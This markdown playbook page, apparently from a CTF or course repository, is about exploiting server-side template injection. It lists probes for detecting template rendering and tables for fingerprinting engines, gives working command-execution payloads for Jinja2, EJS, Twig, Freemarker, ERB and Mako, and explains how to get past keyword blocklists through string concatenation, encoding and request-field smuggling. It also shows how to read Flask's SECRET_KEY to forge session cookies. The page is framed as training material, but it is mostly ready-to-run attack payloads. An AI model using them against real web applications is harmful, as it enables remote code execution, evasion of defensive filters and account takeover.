# Path: server-side template injection (SSTI)

Use when: your text comes back **rendered** — greeting, report header, card/email design, notice
board, preview, custom 404 that prints the path. CWE-1336/94 (+184/179 = blocklist).
Technique note: [ssti](../05-injection/ssti.md).

## 1. Is it a template?
Send as the value (and as a stored note, if it's a board): `zz{{7*7}}zz`, `zz${7*7}zz`, `zz<%= 7*7 %>zz`, `zz#{7*7}zz`.
```bash
python scripts/injection/ssti_probe.py "$T/report" --data 'header=FUZZ'
python SSTImap/sstimap.py -u "$T/report" -d 'header=*' -m POST             # standard tool
```
| You see | Go |
|---|---|
| `zz49zz` for `{{7*7}}` | §2 |
| `zz49zz` for `<%= 7*7 %>` | EJS (Node) / ERB (Ruby) → §3 (inj6) |
| `zz49zz` for `${7*7}` | Freemarker/Velocity/Thymeleaf/Mako → §3 |
| `zz49zz` for `#{7*7}` | Pug / Ruby → §3 |
| `{{7*7}}` echoed literally, `<b>` not escaped | not a template → [xss](xss.md) |
| `49` from plain `7*7` (no braces) | eval of an expression → [code-injection](../05-injection/code-injection.md) |
| "(render failed)" / error / note disappears | it **is** parsed, maybe filtered → §4 |
| nothing anywhere | other field; stored output may show on another page (board, preview, PDF, email) |

## 2. Which `{{ }}` engine?
| Send | You see | Engine |
|---|---|---|
| `{{7*'7'}}` | `7777777` | **Jinja2** (Python) |
| `{{7*'7'}}` | `49` | Twig (PHP) |
| `{{config}}` | `<Config {…}>` | Flask `render_template_string` → `config`, `request` exist (inj3) |
| `{{config}}` | empty | plain `jinja2.Template` → use `lipsum`/`cycler` only |
| `{{constructor.constructor('return 7*7')()}}` | `49` | Handlebars/Angular-ish JS |

## 3. Run a command (pick the engine's line)
```
Jinja2  {{ lipsum.__globals__.os.popen('cat /flag/flag').read() }}
        {{ cycler.__init__.__globals__.os.popen('cat /flag/flag').read() }}
EJS     <%= process.getBuiltinModule('child_process').execSync('cat /flag/flag').toString() %>
        <%= global.process.mainModule.require('child_process').execSync('cat /flag/flag') %>
Twig    {{['cat /flag/flag']|filter('system')}}
Freemkr <#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag/flag")}
ERB     <%= `cat /flag/flag` %>        Mako ${__import__('os').popen('cat /flag/flag').read()}
```
| You see | Go |
|---|---|
| `flag{` | done |
| `uid=` works, flag elsewhere | `ls -la /`, `env` → [find-the-flag](../11-post-exploitation/find-the-flag.md) |
| `require is not defined` (EJS) | use the `process.getBuiltinModule` / `mainModule` lines |
| "(render failed)" now but `{{7*7}}` worked | §4 |
| tool instead: | `sstimap -u "$T/report" --data 'header=*'` → [sstimap](../tools/sstimap.md) |

## 4. Payload fails: filter or mistake? (mt4)
1. How does an error look? `{{1/0}}`.
2. Send the **words as plain text** (no braces): `abc popen xyz`. Plain text never fails in Jinja →
   if it disappears / "render failed", the **filter** hit that word.
3. Build the chain one piece at a time; the first piece that fails is the one to rebuild.
```bash
python scripts/injection/ssti_filter_probe.py "$T/post" --data "message=FUZZ" --view "$T/"           # which words are blocked
python scripts/injection/ssti_filter_probe.py "$T/post" --data "message=FUZZ" --view "$T/" --chain   # where the chain breaks
```
Standard tools: Burp Intruder on `message` with the words of the chain (`__class__`, `config`,
`request`, `self`, `_`, `.`, `[`, `|attr`…) one per request to see which are blocked (read the
result page in Repeater if the output is stored); then send the chain growing one piece at a time
in Repeater. SSTImap mostly gives up behind a blocklist.
| Blocked piece | Rebuild with |
|---|---|
| a word as attribute (`popen`, `read`, `globals`) | `\|attr('po'~'pen')`, `\|attr('nepop'\|reverse)` |
| the word, and CWE-179 on the card (validated before decoding) | `%70%6fpen`, `&#112;open`, fullwidth `ｐｏｐｅｎ` |
| `_` | `request.form.x` with `&x=__globals__` in the body; `'\x5f\x5f'` |
| `.` / `[ ]` | `\|attr('x')` / `['x']` |
| quotes | `request.form.c`, `request.args.c` |
| `{{ }}` | `{% print(…) %}` |
| `flag`, `cat` in the command | put the command in another field: `popen(request.form.c)` + `&c=cat /flag/flag` |
| `popen`/`os` unreachable | read directly: `__builtins__.open('/flag/flag').read()`, `os.read(os.open('/flag/flag',0),200)` |
Full table + tested payloads: [ssti §4](../05-injection/ssti.md#4-blocklist-bypass-jinja2--rebuild-the-blocked-piece),
worked exam case: [mt4](../challenges/midterm-2026/mt4-opsmonitor/README.md).

## 5. No RCE possible but you can read objects
`{{config.SECRET_KEY}}` → forge Flask session cookies ([next.md](next.md#a-framework-secret-key));
`{{ lipsum.__globals__.os.environ }}` → flag in env?
